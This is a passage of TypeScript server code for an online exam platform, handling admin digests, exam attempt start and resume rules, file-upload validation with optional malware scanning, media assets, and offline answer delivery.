  const newSubs = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.status === "submitted" && (a.submittedAt ?? "") >= since && !examOf(a.examId)?.practice);
  const pendingGrading = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.gradingStatus === "pending_review").length;
  const openAppeals = db.data!.regradeRequests.filter((r) => r.tenantId === tenantId && r.status === "open").length;
  const scores = newSubs.map((a) => a.score ?? 0);
  const avg = scores.length ? Math.round(scores.reduce((s, x) => s + x, 0) / scores.length) : null;
  const passed = newSubs.filter((a) => a.passed).length;
  const inProgress = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.status === "in_progress").length;
  if (newSubs.length === 0 && pendingGrading === 0 && openAppeals === 0 && inProgress === 0) return null;
  const org = getOrgSettings(tenantId).name || "Oriole";
  const consoleUrl = `${env.appUrl}/dashboard`;
  const subject = `${org} ${periodLabel} digest — ${newSubs.length} new submission${newSubs.length === 1 ? "" : "s"}`;
  const text = [
    `${org} — ${periodLabel} summary`,
    ``,
    `New submissions: ${newSubs.length}${avg !== null ? ` (avg ${avg}%, ${passed} passed)` : ""}`,
    `In progress now: ${inProgress}`,
    `Awaiting grading: ${pendingGrading}`,
    `Open regrade requests: ${openAppeals}`,
    ``,
    `Sign in to your console for the full breakdown: ${consoleUrl}`,
    ``,
    `— ${org} Assess`,
  ].join("\n");

  const stat = (label: string, value: string | number, badge?: string) =>
    `<tr>
      <td style="padding:8px 0;border-bottom:1px solid #f0f0f0;font-size:13px;color:#6b7280">${label}</td>
      <td style="padding:8px 0;border-bottom:1px solid #f0f0f0;font-size:14px;font-weight:700;color:#111827;text-align:right">${value}${badge ? `<span style="margin-left:6px;font-size:11px;font-weight:600;color:#6b7280">${badge}</span>` : ""}</td>
    </tr>`;

  const html = buildHtml(
    `<p style="margin:0 0 6px;font-size:13px;color:#6b7280;text-transform:uppercase;letter-spacing:.5px">${periodLabel} summary</p>
     <p style="margin:0 0 20px;font-size:17px;font-weight:700;color:#111827">${esc(org)}</p>
     <table role="presentation" cellpadding="0" cellspacing="0" style="width:100%;border-top:1px solid #f0f0f0;margin-bottom:20px">
       ${stat("New submissions", newSubs.length, avg !== null ? `avg ${avg}% · ${passed} passed` : "")}
       ${stat("In progress now", inProgress)}
       ${stat("Awaiting grading", pendingGrading)}
       ${stat("Open regrade requests", openAppeals)}
     </table>
     ${ctaButton("Open admin console", consoleUrl)}`,
    "admin",
  );

  return { subject, text, html };
}

/** Email the summary digest to one tenant's admins. Returns the number emailed. */
async function sendAdminDigest(tenantId: string, sinceMs: number, periodLabel: string): Promise<number> {
  const digest = buildDigest(tenantId, sinceMs, periodLabel);
  if (!digest) return 0;
  const admins = db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "admin");
  let sent = 0;
  for (const a of admins) {
    try { await sendMail(a.email, digest.subject, digest.text, digest.html, tenantId); sent++; } catch { /* best-effort */ }
  }
  const s = getOrgSettings(tenantId);
  s.digestLastSentAt = now();
  await db.upsert("settings", s);
  return sent;
}

/** Periodic check: send each tenant's configured daily/weekly digest when due. */
/** Activates/completes scheduled maintenance windows as their times arrive.
 *  Idempotent per tick (only acts on windows still in the state it expects),
 *  so a missed tick just catches up on the next one instead of double-firing. */
async function maintenanceWindowSweep() {
  const nowMs = Date.now();
  for (const w of db.data!.maintenanceWindows) {
    if (w.status === "scheduled" && new Date(w.startAt).getTime() <= nowMs) {
      w.status = "active";
      await db.upsert("maintenanceWindows", w);
      const record = { id: "platform" as const, enabled: true, message: w.message, updatedAt: now(), updatedBy: "Scheduled maintenance window" };
      db.data!.maintenance = [record];
      await db.upsert("maintenance", record);
      await superAdminAuditStore.add({ id: nanoid(10), at: now(), actorId: "system", actorName: "System", action: "superadmin.maintenance.window_activated", target: w.message || "(no message)" });
    } else if (w.status === "active" && new Date(w.endAt).getTime() <= nowMs) {
      w.status = "completed";
      await db.upsert("maintenanceWindows", w);
      const record = { id: "platform" as const, enabled: false, message: "", updatedAt: now(), updatedBy: "Scheduled maintenance window" };
      db.data!.maintenance = [record];
      await db.upsert("maintenance", record);
      await superAdminAuditStore.add({ id: nanoid(10), at: now(), actorId: "system", actorName: "System", action: "superadmin.maintenance.window_completed", target: w.message || "(no message)" });
    }
  }
}

async function digestSweep() {
  for (const tenant of db.data!.tenants) {
    const s = getOrgSettings(tenant.id);
    const freq = s.digestFrequency ?? "off";
    if (freq === "off") continue;
    const periodMs = freq === "daily" ? 24 * 3_600_000 : 7 * 24 * 3_600_000;
    const last = s.digestLastSentAt ? new Date(s.digestLastSentAt).getTime() : 0;
    if (Date.now() - last < periodMs) continue;
    await sendAdminDigest(tenant.id, Date.now() - periodMs, freq === "daily" ? "daily" : "weekly");
  }
}

app.post("/api/attempts", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const { registrationId } = req.body ?? {};
  const reg = db.data!.registrations.find((r) => r.id === registrationId && r.candidateId === user.id);
  if (!reg) return res.status(404).json({ error: "Registration not found." });
  // Exams are taken on a computer: a phone or tablet can't start one, even by calling this directly.
  if (isMobileUserAgent(req.get("user-agent"))) return res.status(403).json({ error: MOBILE_EXAM_BLOCKED_MESSAGE, mobileBlocked: true });
  const exam = db.data!.exams.find((e) => e.id === reg.examId)!;

  // Safe Exam Browser: if this exam is bound to SEB, reject any session that
  // isn't a verified SEB request (this is the hard, OS-level lockdown gate).
  const seb = verifyLockedBrowser(req, exam);
  if (!seb.ok) return res.status(403).json({ error: seb.reason, sebRequired: true, launchUrl: exam.lockdown?.sebLaunchUrl ?? null });

  // One sitting per registration: once an attempt is submitted, the exam can't
  // be retaken — not by reloading, not from a different browser/device. This is
  // the authoritative server-side guard (the client also redirects to results).
  // Practice exams are exempt so they can be re-attempted for self-study.
  if (!exam.practice) {
    const submitted = db.data!.attempts.find((a) => a.registrationId === reg.id && a.status === "submitted");
    if (submitted) {
      return res.status(409).json({ error: "You have already completed this exam. It cannot be retaken." });
    }
  }

  // Resume an in-progress attempt if one exists.
  let attempt =
    db.data!.attempts.find((a) => a.registrationId === reg.id && a.status === "in_progress") ?? null;

  if (!attempt) {
    // A candidate may only sit the exam once an admin has confirmed their registration.
    if (reg.approval !== "confirmed") {
      return res.status(403).json({ error: "Your registration is awaiting confirmation by an administrator." });
    }
    // Enforce the scheduled availability window for a fresh attempt.
    const nowMs = Date.now();
    const schedIso = scheduledStartIso(reg, exam);
    if (schedIso && nowMs < new Date(schedIso).getTime()) {
      return res.status(403).json({ error: "This exam is not open yet." });
    }
    if (exam.availableUntil && nowMs > new Date(exam.availableUntil).getTime()) {
      return res.status(403).json({ error: "This exam has closed." });
    }
    // 30-minute late rule: a candidate who hasn't started within the grace window
    // after the scheduled start is locked out and flagged "was 30 min late".
    if (schedIso && !exam.practice) {
      const lateCutoff = new Date(schedIso).getTime() + LATE_GRACE_MIN * 60_000;
      if (nowMs > lateCutoff) {
        reg.flaggedLate = true;
        reg.lateReason = `was ${LATE_GRACE_MIN} min late`;
        await db.upsert("registrations", reg);
        return res.status(403).json({
          error: `You can no longer start this exam — you were more than ${LATE_GRACE_MIN} minutes late. This has been recorded.`,
          lateFlag: true,
        });
      }
    }
    attempt = {
      id: nanoid(12),
      tenantId: user.tenantId,
      registrationId: reg.id,
      examId: exam.id,
      candidateId: user.id,
      startedAt: now(),
      submittedAt: null,
      durationMinutes: exam.durationMinutes,
      score: null,
      passed: null,
      status: "in_progress",
    };
    // Freeze a per-attempt question set + option order so every candidate gets a
    // different order (and optionally a different random subset of a pool).
    const pool = db.data!.questions.filter((q) => q.examId === exam.id);
    const shuf = exam.shuffleQuestions !== false;
    let ids: string[];
    if (exam.blueprint?.length) {
      // Blueprint assembly: draw N questions per topic tag (case-insensitive).
      ids = [];
      for (const bp of exam.blueprint) {
        const tagged = pool.filter((q) => (q.tags ?? []).some((t) => t.toLowerCase() === bp.tag.toLowerCase())).map((q) => q.id);
        const drawn = shuf ? shuffle(tagged, Math.random) : tagged;
        ids.push(...(bp.count > 0 ? drawn.slice(0, bp.count) : drawn));
      }
      ids = [...new Set(ids)]; // a question may carry two blueprint tags
    } else if (exam.sections?.length) {
      // Keep sections in their defined order; shuffle within each, and draw a
      // random subset per section when that section is configured as a pool.
      ids = [];
      const buckets: { id: string | null; draw?: number }[] = [...exam.sections.map((sct) => ({ id: sct.id, draw: sct.drawCount })), { id: null }];
      for (const b of buckets) {
        let inSec = pool.filter((q) => (q.sectionId ?? null) === b.id).map((q) => q.id);
        inSec = shuf ? shuffle(inSec, Math.random) : inSec;
        if (b.draw && b.draw > 0 && b.draw < inSec.length) inSec = inSec.slice(0, b.draw);
        ids.push(...inSec);
      }
      if (exam.questionsPerAttempt && exam.questionsPerAttempt > 0 && exam.questionsPerAttempt < ids.length) {
        ids = ids.slice(0, exam.questionsPerAttempt);
      }
    } else {
      ids = chooseQuestionIds(pool.map((q) => q.id), exam.questionsPerAttempt, shuf, Math.random);
    }
    const byId = new Map(pool.map((q) => [q.id, q] as const));
    const optionOrders: Record<string, string[]> = {};
    for (const id of ids) {
      const q = byId.get(id);
      if (!q) continue;
      // The "options" to freeze depend on type: choices use q.options; matching
      // freezes the right-hand values; ordering freezes the items (always shuffled
      // so the correct sequence is never revealed by the served order).
      const opts = q.type === "matching" ? (q.matchPairs ?? []).map((p) => p.right)
        : q.type === "ordering" ? (q.sequence ?? [])
        : q.options;
      if (opts?.length) {
        const doShuffle = exam.shuffleOptions !== false || q.type === "ordering";
        optionOrders[id] = doShuffle ? shuffle(opts, Math.random) : [...opts];
      }
    }
    // Freeze random variable values for parameterized questions, so the candidate
    // sees the same numbers on resume and grading uses exactly those values.
    const paramValues: Record<string, Record<string, number>> = {};
    for (const id of ids) {
      const q = byId.get(id);
      if (!q || q.type !== "parameterized" || !q.paramVariables?.length) continue;
      const vars: Record<string, number> = {};
      for (const pv of q.paramVariables) {
        const lo = Math.min(pv.min, pv.max), hi = Math.max(pv.min, pv.max);
        const f = Math.pow(10, Math.max(0, pv.decimals | 0));
        vars[pv.name] = Math.round((Math.random() * (hi - lo) + lo) * f) / f;
      }
      paramValues[id] = vars;
    }
    attempt.questionIds = ids;
    attempt.optionOrders = optionOrders;
    attempt.paramValues = paramValues;
    db.data!.attempts.push(attempt);
    reg.status = "in_progress";
    await db.upsert("attempts", attempt);
    await db.upsert("registrations", reg);
  }

  // Study streak: sitting an exam or practice test counts as studying today.
  const sd = nextStreak(user.lastActiveDay, user.streak, Date.now());
  if (sd.changed) {
    user.streak = sd.streak;
    user.lastActiveDay = sd.day;
    await db.upsert("users", user);
  }

  const questions = servedPublicQuestions(attempt!);

  const existingAnswers = (await answerStore.forAttempt(attempt!.id))
    .map((a) => ({ questionId: a.questionId, value: a.value }));

  res.json({ attempt, exam: examForStudent(exam), questions, answers: existingAnswers, deadlineAt: new Date(attemptDeadlineMs(attempt!)).toISOString(), serverNow: now(), codeRunner: codeRunnerEnabled(), deliveryToken: deliveryToken(attempt!.id, user.id) });
});

// Code execution is OFF by default — the Run/Test buttons stay hidden until an
// admin provisions a runner and sets CODE_RUNNER_ENABLED=1 (no redeploy needed).
function codeRunnerEnabled(): boolean {
  return process.env.CODE_RUNNER_ENABLED === "1";
}

// Run a snippet of candidate code against optional stdin, via the external runner.
// Used by `code` questions (the Monaco editor's Run / Test buttons).
app.post("/api/code/run", requireAuth, async (req, res) => {
  if (!codeRunnerEnabled()) return res.status(503).json({ error: "Code running is disabled." });
  const { language, code, stdin } = req.body ?? {};
  if (!CODE_LANGUAGES.includes(language)) return res.status(400).json({ error: "Unsupported language." });
  if (typeof code !== "string" || !code.trim()) return res.status(400).json({ error: "Nothing to run." });
  if (code.length > 50_000) return res.status(413).json({ error: "Code is too long to run." });
  try {
    const result = await runCode(language, code, typeof stdin === "string" ? stdin : "");
    res.json(result);
  } catch {
    res.status(502).json({ error: "The code runner is unavailable right now. Your answer is still saved." });
  }
});

app.get("/api/attempts/:id", requireAuth, async (req, res, next) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId)!;
  const seb = verifyLockedBrowser(req, exam);
  if (!seb.ok) return res.status(403).json({ error: seb.reason, sebRequired: true, launchUrl: exam.lockdown?.sebLaunchUrl ?? null });
  const questions = servedPublicQuestions(attempt);
  const answers = (await answerStore.forAttempt(attempt.id))
    .map((a) => ({ questionId: a.questionId, value: a.value }));
  // The server's own count of confirmed violations, so a reload or a second computer starts from the true number.
  const events = exam.proctored ? await proctorStore.forAttempt(attempt.id).catch((error) => { next(error); return null; }) : [];
  if (!events) return;
  const visibleEvents = cleanEvents(events, attempt.submittedAt);
  res.json({ attempt, exam: examForStudent(exam), questions, answers, flagCount: flaggedCount(visibleEvents), integrity: scoreOf(visibleEvents), deadlineAt: new Date(attemptDeadlineMs(attempt)).toISOString(), serverNow: now(), codeRunner: codeRunnerEnabled(), deliveryToken: deliveryToken(attempt.id, user.id) });
});

// Lightweight control channel the candidate's exam polls for live proctor actions.
app.get("/api/attempts/:id/control", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  res.json({
    paused: !!attempt.paused,
    pauseReason: attempt.pauseReason ?? null,
    terminated: !!attempt.terminated || attempt.status === "submitted",
    terminationReason: attempt.terminationReason ?? null,
    messages: attempt.proctorMessages ?? [],
    deadlineAt: new Date(attemptDeadlineMs(attempt)).toISOString(),
    serverNow: now(),
    geofenceLocked: !!attempt.geofenceLocked,
    geofenceOutsideSince: attempt.geofenceOutsideSince ?? null,
    geofencePauseAuto: !!attempt.geofencePauseAuto,
  });
});

// Allowlist of file-upload answer MIME types. Excludes HTML/SVG/scripts/executables
// so a grader who downloads a submission can't be served something that executes.
const ALLOWED_UPLOAD_TYPES = new Set([
  "application/pdf", "text/plain", "text/csv", "application/zip",
  "image/png", "image/jpeg", "image/gif", "image/webp",
  "application/msword", "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
  "application/vnd.ms-excel", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
  "application/vnd.ms-powerpoint", "application/vnd.openxmlformats-officedocument.presentationml.presentation",
]);
// Optional cloud malware scan (Cloudmersive Virus Scan API) for file-upload
// answers. Off by default — only runs when CLOUDMERSIVE_API_KEY is set, same
// opt-in pattern as the code runner / SMS provider. Fails OPEN: if the service
// is unreachable, times out, or errors, the upload is allowed through (logged,
// not surfaced to the candidate) rather than blocking a legitimate exam
// submission over a transient AV-provider outage — the MIME allowlist and
// content-sniff above already block the most common attack vectors on their
// own, so this is a defense-in-depth layer, not the only line of defense.
async function scanForMalware(buf: Buffer): Promise<{ clean: boolean; reason?: string }> {
  const apiKey = process.env.CLOUDMERSIVE_API_KEY;
  if (!apiKey) return { clean: true };
  try {
    const form = new FormData();
    form.append("inputFile", new Blob([new Uint8Array(buf)]), "upload");
    const res = await fetch("https://api.cloudmersive.com/virus/scan/file", {
      method: "POST",
      headers: { Apikey: apiKey },
      body: form,
      signal: AbortSignal.timeout(15000),
    });
    if (!res.ok) { logger.warn({ status: res.status }, "AV scan request failed — allowing upload through"); return { clean: true }; }
    const result = (await res.json()) as { CleanResult?: boolean };
    if (result.CleanResult === false) return { clean: false, reason: "This file was flagged by malware scanning and can't be accepted." };
    return { clean: true };
  } catch (e) {
    logger.warn({ err: e }, "AV scan errored — allowing upload through");
    return { clean: true };
  }
}

async function validateUploadAnswer(value: string): Promise<{ ok: boolean; reason?: string }> {
  let meta: { type?: string; data?: string };
  try { meta = JSON.parse(value); } catch { return { ok: false, reason: "Invalid file upload." }; }
  const data = typeof meta?.data === "string" ? meta.data : "";
  if (!data.startsWith("data:")) return { ok: false, reason: "Invalid file upload." };
  if (data.length > 2_500_000) return { ok: false, reason: "File is too large." };
  const type = String(meta.type ?? "").toLowerCase().split(";")[0].trim();
  if (!ALLOWED_UPLOAD_TYPES.has(type)) return { ok: false, reason: "That file type isn't allowed. Use PDF, an image (PNG/JPG/GIF/WebP), text/CSV, an Office document, or a ZIP." };
  if (looksLikeMarkupOrScript(data)) return { ok: false, reason: "That file looks like markup or a script and isn't allowed." };
  try {
    const raw = Buffer.from(data.slice(data.indexOf(",") + 1), "base64");
    const scan = await scanForMalware(raw);
    if (!scan.clean) return { ok: false, reason: scan.reason };
  } catch { /* decode failure shouldn't block — already validated as a data: URL above */ }
  return { ok: true };
}

// Media assets (Language & Media Assessment module, Phase 2) — capped base64
// blobs in their own off-mirror table (never inline on a Question row, which
// IS mirrored into memory), served only through an authenticated,
// ownership-checked endpoint. This is a "lean" reuse of the same storage
// model file_upload/Book already use, not real signed-URL/CDN streaming —
// the app has no object storage to build that on (see CHANGELOG).
const MEDIA_MIME: Record<MediaAsset["kind"], Set<string>> = {
  image: new Set(["image/png", "image/jpeg", "image/gif", "image/webp"]),
  audio: new Set(["audio/mpeg", "audio/mp3", "audio/wav", "audio/x-wav", "audio/aac", "audio/ogg"]),
  video: new Set(["video/mp4", "video/webm", "video/quicktime"]),
  pdf: new Set(["application/pdf"]),
};
// Sit between the existing 2.5MB file_upload cap and the 25MB Book cap — these
// blobs live in a dedicated off-mirror table, not inline on a mirrored row.
const MEDIA_MAX_BYTES: Record<MediaAsset["kind"], number> = {
  image: 5_000_000, audio: 15_000_000, video: 40_000_000, pdf: 20_000_000,
};

// Lightweight status check for the Exam Builder's type picker — an exam author
// (facilitator) may not hold system.settings, so this doesn't expose full
// OrgSettings, just the one flag needed to decide whether to show the type.
app.get("/api/admin/media/status", requirePermission("exams.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  res.json({ enabled: !!(tenantId && getOrgSettings(tenantId).mediaAssessmentEnabled) });
});

app.post("/api/admin/media", requirePermission("exams.edit"), async (req, res) => {
  const user = currentUser(req)!;
  const { kind, examId, data } = req.body ?? {};
  if (!["image", "audio", "video", "pdf"].includes(kind)) return res.status(400).json({ error: "Invalid media kind." });
  const exam = db.data!.exams.find((e) => e.id === examId && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  if (typeof data !== "string" || !data.startsWith("data:")) return res.status(400).json({ error: "Invalid upload." });
  const type = data.slice(5, data.indexOf(";")).toLowerCase();
  if (!MEDIA_MIME[kind as MediaAsset["kind"]].has(type)) {
    return res.status(400).json({ error: "That file type isn't allowed for this media kind." });
  }
  if (data.length > MEDIA_MAX_BYTES[kind as MediaAsset["kind"]]) return res.status(400).json({ error: "File is too large." });
  if (looksLikeMarkupOrScript(data)) return res.status(400).json({ error: "That file looks like markup or a script and isn't allowed." });
  let sizeBytes: number;
  try {
    const raw = Buffer.from(data.slice(data.indexOf(",") + 1), "base64");
    sizeBytes = raw.length;
    const scan = await scanForMalware(raw);
    if (!scan.clean) return res.status(400).json({ error: scan.reason });
  } catch { return res.status(400).json({ error: "Invalid upload." }); }
  const asset: MediaAsset = { id: nanoid(12), kind, mime: type, sizeBytes, dataUrl: data, uploadedBy: user.id, uploadedAt: now(), examId: exam.id };
  await mediaAssetStore.add(asset);
  await recordAudit(req, "media.uploaded", `${kind} (${(sizeBytes / 1024 / 1024).toFixed(1)}MB) for ${exam.title}`);
  res.json({ id: asset.id, kind: asset.kind, mime: asset.mime, sizeBytes: asset.sizeBytes });
});

function serveMediaAsset(res: Response, asset: MediaAsset) {
  const raw = Buffer.from(asset.dataUrl.slice(asset.dataUrl.indexOf(",") + 1), "base64");
  res.setHeader("Content-Type", asset.mime);
  res.setHeader("Cache-Control", "private, no-store");
  res.send(raw);
}

app.get("/api/admin/media/:id", requirePermission("exams.view"), async (req, res) => {
  const asset = await mediaAssetStore.get(String(req.params.id));
  if (!asset) return res.status(404).json({ error: "Media not found." });
  const exam = db.data!.exams.find((e) => e.id === asset.examId && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Media not found." });
  serveMediaAsset(res, asset);
});

// Candidate-facing: no signed URL, but not a public one either — the asset
// must actually belong to a media_comprehension question served in THIS
// candidate's own attempt, or the request is rejected.
app.get("/api/attempts/:id/media/:assetId", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const assetId = String(req.params.assetId);
  const owned = servedQuestions(attempt).some(
    (q) => q.type === "media_comprehension" && (q.mediaAssetIds ?? []).includes(assetId),
  );
  if (!owned) return res.status(403).json({ error: "Forbidden." });
  const asset = await mediaAssetStore.get(assetId);
  if (!asset) return res.status(404).json({ error: "Media not found." });
  serveMediaAsset(res, asset);
});

/** One write at a time per attempt: answers, late recoveries and the final grading of the SAME attempt queue up behind each other
 *  instead of overlapping (an answer saved while the exam is being graded could otherwise be lost). Never call it from inside
 *  another withAttemptWrite for the same attempt — it would wait for itself. */
const attemptWrites = new Map<string, Promise<unknown>>();
function withAttemptWrite<T>(id: string, write: () => Promise<T>): Promise<T> {
  const task = (attemptWrites.get(id) ?? Promise.resolve()).catch(() => {}).then(write);
  attemptWrites.set(id, task);
  return task.finally(() => {
    if (attemptWrites.get(id) === task) attemptWrites.delete(id);
  });
}

/** When the server last heard from each OPEN attempt's exam page, before the deadline (see lateRecovery.ts). In memory: after a
 *  restart it is empty, and an unknown value is never held against a student. Entries are dropped after 4 days. */
const lastContact = new Map<string, number>();
setInterval(() => {
  const cutoff = Date.now() - 4 * 24 * 60 * 60 * 1000;
  for (const [id, at] of lastContact) if (at < cutoff) lastContact.delete(id);
}, 60 * 60 * 1000).unref();

/** Notes that this open attempt's page just talked to the server. After the deadline it never moves, so contact that only
 *  happens once time has run out (for example the page reconnecting and sending its saved answers) doesn't count as "online". */
function noteContact(attempt: Attempt) {
  if (attempt.status === "in_progress" && Date.now() <= attemptDeadlineMs(attempt)) lastContact.set(attempt.id, Date.now());
}

/** What happened to one answer that a student's computer handed in. `status` is the HTTP status the signed-in route answers with. */
interface AnswerOutcome { status: number; body: Record<string, unknown>; recoveredPrompt?: string }

/**
 * Saves ONE answer for an attempt. Shared by the signed-in route (POST /api/attempts/:id/answer) and the delivery route
 * (POST /api/deliver), so both follow exactly the same rules:
 *  - while the exam is open, the usual checks (Safe Exam Browser, the deadline, a question that was really served);
 *  - once it has closed, an answer written on the student's computer BEFORE the deadline is still accepted for a few days
 *    (see lateSyncEligible), marked "recovered late" so the teacher can see it, and the score is brought up to date.
 * `viaDelivery` means the request carries no sign-in (it came with a delivery token): the Safe Exam Browser check is then
 * skipped only for a CLOSED exam, where nothing about the exam is being shown or answered any more.
 */
async function acceptAnswer(
  attempt: Attempt,
  input: { questionId?: unknown; value?: unknown; clientSavedAt?: unknown },
  opts: { req: Request; viaDelivery?: boolean },
): Promise<AnswerOutcome> {
  const { questionId, value, clientSavedAt } = input;
  const deadline = attemptDeadlineMs(attempt);
  const closed = attempt.status !== "in_progress";
  // Take it, take it as a late recovery, or refuse it (see answerIntake.ts). A late answer needs a believable "written at" time
  // AND proof of an outage: the server stopped hearing from the student's exam page before the deadline. A student who was online
  // right up to the deadline has nothing to recover, and a late answer from them would only be a way to edit after the exam.
  const decision = decideIntake({
    closed, deadlineMs: deadline, nowMs: Date.now(), clientSavedAt, lastContactMs: lastContact.get(attempt.id),
    lateEligible: closed && lateSyncEligible(attempt, deadline, clientSavedAt),
  });
  const lateSync = decision === "late";
  const gapRecovery = decision === "gap";
  if (decision === "closed") return { status: 409, body: { error: "Attempt already submitted." } };
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  if (!(opts.viaDelivery && closed)) {
    const seb = verifyLockedBrowser(opts.req, exam);
    if (!seb.ok) return { status: 403, body: { error: seb.reason, sebRequired: true } };
  }
  // Hard close: no answers accepted once the server-side deadline has passed
  // — unless this is a legitimate late recovery (decided above).
  if (decision === "timeup") return { status: 409, body: { error: "Time is up — this exam has closed." } };
  if (typeof questionId !== "string") return { status: 400, body: { error: "Invalid question." } };
  const question = servedQuestions(attempt).find((q) => q.id === questionId);
  if (!question) return { status: 400, body: { error: "Invalid question." } };
  if (question.type === "file_upload" && value) {
    const v = await validateUploadAnswer(String(value));
    if (!v.ok) return { status: 400, body: { error: v.reason } };
  }

  // The stored answer with the new value (or a new one whose id is fixed by attempt + question, so two first saves arriving at
  // once end up as ONE row). It carries the stored answer's "set at" time, which is what the next check compares against.
  const answer = await answerStore.prepareResponse(attempt.id, questionId, value);
  // A copy of this answer that was set before the stored one (it took the slower route here) must not overwrite it.
  if (isStaleAnswer(answer.clientSavedAt, clientSavedAt)) return { status: 200, body: { ok: true, stale: true } };
  const answerStamp = trustedStamp(clientSavedAt);
  if (answerStamp !== undefined) answer.clientSavedAt = answerStamp;

  if (lateSync || gapRecovery) { answer.recoveredLate = true; answer.receivedAt = now(); }

  if (lateSync) {
    // Re-grade just this one answer and refresh the attempt's aggregate score
    // — the attempt is already submitted, so every other already-graded
    // answer is left untouched rather than re-running the whole exam's grading.
    const r = gradeOne(paramComputed(question, attempt), answer.value, { negativeMarking: exam?.negativeMarking ?? 0, partialCredit: exam?.partialCredit ?? false });
    answer.awardedPoints = r.awarded;
    answer.correct = r.correct;
    answer.needsReview = r.needsReview;
    answer.gradedBy = r.needsReview ? null : "auto";
    await answerStore.upsert(answer);
    if (r.needsReview) attempt.gradingStatus = "pending_review";
    const allAnswers = await answerStore.forAttempt(attempt.id);
    const { passed } = recomputeAttempt(attempt, allAnswers);
    if (attempt.gradingStatus === "auto_graded" && passed) {
      const cert = issueCertificate(attempt);
      if (cert) await db.upsert("certificates", cert);
    }
    await db.upsert("attempts", attempt);
    return { status: 200, body: { ok: true, lateSync: true }, recoveredPrompt: question.prompt.slice(0, 60) };
  }

  await answerStore.upsert(answer);
  return { status: 200, body: { ok: true, ...(gapRecovery ? { lateSync: true } : {}) }, recoveredPrompt: gapRecovery ? question.prompt.slice(0, 60) : undefined };
}

app.post("/api/attempts/:id/answer", requireAuth, async (req, res, next) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  try {
    const out = await withAttemptWrite(attempt.id, () => acceptAnswer(attempt, req.body ?? {}, { req }));
    if (out.recoveredPrompt !== undefined) await recordAudit(req, "attempt.late_sync_accepted", `${attempt.id} · ${out.recoveredPrompt}`);
    res.status(out.status).json(out.body);
  } catch (error) {
    next(error);
  }
});

/**
 * Hands in the saved answers of ONE attempt, authenticated by the attempt's delivery token instead of a sign-in. This is how
 * answers still arrive when the student's browser is closed or signed out: the computer keeps the token with the answers, and
 * its background sender (or the page, next time Oriole is opened) posts them here. The token only works for that one attempt,
 * and every answer goes through the same rules as the normal route (acceptAnswer); an exam that has not closed still needs
 * Safe Exam Browser when the exam requires it.
 */
app.post("/api/deliver", async (req, res) => {
  const who = verifyDeliveryToken(req.body?.token);
  if (!who) return res.status(401).json({ error: "This delivery link is not valid or has expired." });
  const user = db.data!.users.find((u) => u.id === who.userId && u.role === "candidate");
  const attempt = user ? db.data!.attempts.find((a) => a.id === who.attemptId && a.candidateId === user.id) : undefined;
  if (!user || !attempt) return res.status(404).json({ error: "Attempt not found." });
  if (user.tenantId && db.data!.tenants.find((t) => t.id === user.tenantId)?.status === "suspended") return res.status(403).json({ error: "This school's account is suspended." });

  const answers: { questionId?: unknown; value?: unknown; savedAt?: unknown }[] = Array.isArray(req.body?.answers) ? req.body.answers.slice(0, 500) : [];
  const results: { questionId: unknown; ok: boolean; status: number; stale?: boolean; late?: boolean; error?: string }[] = [];
  let recovered = 0;
  for (const a of answers) {
    const out = await withAttemptWrite(attempt.id, () => acceptAnswer(attempt, { questionId: a?.questionId, value: a?.value, clientSavedAt: a?.savedAt }, { req, viaDelivery: true }));
    const ok = out.status === 200;
    if (out.recoveredPrompt !== undefined) recovered++;
    results.push({ questionId: a?.questionId, ok, status: out.status, stale: out.body.stale === true || undefined, late: out.body.lateSync === true || undefined, error: ok ? undefined : String(out.body.error ?? "Not accepted.") });
  }
  if (recovered > 0) {
    await auditStore.add({ id: nanoid(10), at: now(), tenantId: user.tenantId, actorId: user.id, actorName: user.name, action: "attempt.late_sync_accepted", target: `${attempt.id} · ${recovered} answer${recovered === 1 ? "" : "s"} delivered after the exam closed` });
  }

  // The student finished while offline: finish the attempt now, exactly as the normal Submit does (an attempt that has already
  // closed is left as it is).
  let finishError: string | undefined;
  if (req.body?.finish === true && attempt.status === "in_progress") {
    const seb = verifyLockedBrowser(req, db.data!.exams.find((e) => e.id === attempt.examId));
    if (seb.ok) await finalizeAttempt(attempt);
    else finishError = seb.reason;
  }
  res.json({ results, attemptStatus: attempt.status, finished: attempt.status === "submitted", finishError });
});

app.post("/api/attempts/:id/proctor-event", requireAuth, async (req, res, next) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  return withAttemptWrite(attempt.id, async () => {
    // Order the flag with submission so a confirmed exit is always an in-exam event.
    if (attempt.status === "submitted") {
      return res.json({ ok: true, ignored: "submitted", autoSubmitted: !!attempt.terminated, terminationReason: attempt.terminationReason });
    }
    const { type, severity, message } = req.body ?? {};
    if (!(PROCTOR_EVENT_TYPES as readonly string[]).includes(type)) {
      return res.status(400).json({ error: "Unknown event type." });
    }
    const onBreak = inEventGrace(attempt);
    // The first moments of an exam (the camera prompt, going full screen) are not held against the student: recorded, not counted.
    const starting = !onBreak && inExamStartGrace(attempt, type);
    const safeSeverity: ProctorEvent["severity"] =
